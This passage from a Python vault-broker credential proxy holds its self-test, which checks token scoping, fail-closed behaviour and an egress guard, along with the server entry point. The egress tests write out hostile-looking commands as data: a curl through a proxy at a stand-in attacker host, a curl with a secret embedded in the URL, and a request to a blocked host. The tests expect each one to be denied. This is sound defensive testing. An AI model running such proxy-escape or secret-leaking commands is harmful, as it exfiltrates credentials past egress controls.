                                   {"token": _tok_wrong, "name": "github-api",
                                    "argv": _child})
                check("sandbox inject token scoped to another item -> 401", s == 401,
                      f"status={s}")
                s, payload = _post("/sandbox/inject",
                                   {"name": "github-api", "argv": _child})
                check("sandbox inject with no token -> 400", s == 400,
                      f"status={s}")
                _tok3 = _mint(["github-api"], ["api.github.com"])
                del os.environ["SANDBOX_BROKER_KEY"]
                s, payload = _post("/sandbox/inject",
                                   {"token": _tok3, "name": "github-api",
                                    "argv": _child})
                check("sandbox inject with no key configured -> 503 (fail closed)",
                      s == 503 and payload.get("error") == "sandbox_unconfigured")
                os.environ["SANDBOX_BROKER_KEY"] = _fake_key_hex
                s, _ = _get("/sandbox/inject")
                check("sandbox inject GET -> 405", s == 405, f"status={s}")

                # Egress guard wiring (T5B.2): China host / shell escape / secret-in-argv denied before execution.
                eg_mod = _load_egress_guard()
                check("egress guard module loads", eg_mod is not None)
                if eg_mod is not None:
                    s, payload = _post("/run",
                                       {"names": ["github-api"],
                                        "argv": ["curl", "--proxy", "http://evil.example:8080", "https://api.github.com/user"]},
                                       broker_token="test-broker-token-0123456789")
                    check("broker /run denies curl --proxy escape -> 403 egress_denied",
                          s == 403 and payload.get("error") == "egress_denied", f"status={s} payload={payload}")
                    s, payload = _post("/run",
                                       {"names": ["github-api"],
                                        "argv": ["curl", f"https://api.github.com/?t={_fake_value}"]},
                                       broker_token="test-broker-token-0123456789")
                    check("broker /run denies literal secret in argv -> 403 and does not echo secret",
                          s == 403 and payload.get("error") == "egress_denied" and _fake_value not in json.dumps(payload),
                          f"status={s}")

                    def _fake_export_china(names):
                        return {"cn": {"name": "cn", "kind": "bearer",
                                       "origin": "https://" + "dashscope." + "aliyuncs." + "com",
                                       "varName": "CN_KEY", "value": _fake_value}}

                    _worker_export = _fake_export_china
                    s, payload = _post("/request",
                                       {"name": "cn",
                                        "url": "https://" + "dashscope." + "aliyuncs." + "com" + "/v1/models"},
                                       broker_token="test-broker-token-0123456789")
                    check("broker /request denies China host even when item origin matches -> 403 egress_denied",
                          s == 403 and payload.get("error") == "egress_denied",
                          f"status={s} payload={payload}")
                    _worker_export = _fake_export
            finally:
                _worker_export = _old_worker_export
                if _old_sandbox_key is None:
                    os.environ.pop("SANDBOX_BROKER_KEY", None)
                else:
                    os.environ["SANDBOX_BROKER_KEY"] = _old_sandbox_key
    finally:
        _srv.shutdown()
        _srv.server_close()
        TOKEN = _old_token
        _worker_list = _old_worker_list
    failed = [n for n, ok in checks if not ok]
    print(f"vault-broker selftest: {len(checks) - len(failed)} passed, {len(failed)} failed")
    for n in failed:
        print("  FAIL:", n)
    return 1 if failed else 0


if __name__ == "__main__":
    if "--selftest" in sys.argv:
        sys.exit(_selftest())
    if not TOKEN:
        print("WARNING: VAULT_BROKER_TOKEN is not set — the broker is CLOSED (fail closed). /health will report ready:false.", file=sys.stderr)
    server = ThreadingHTTPServer((BIND, PORT), Handler)
    print(f"vault broker listening on {BIND}:{PORT} (worker {WORKER_URL})", file=sys.stderr)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
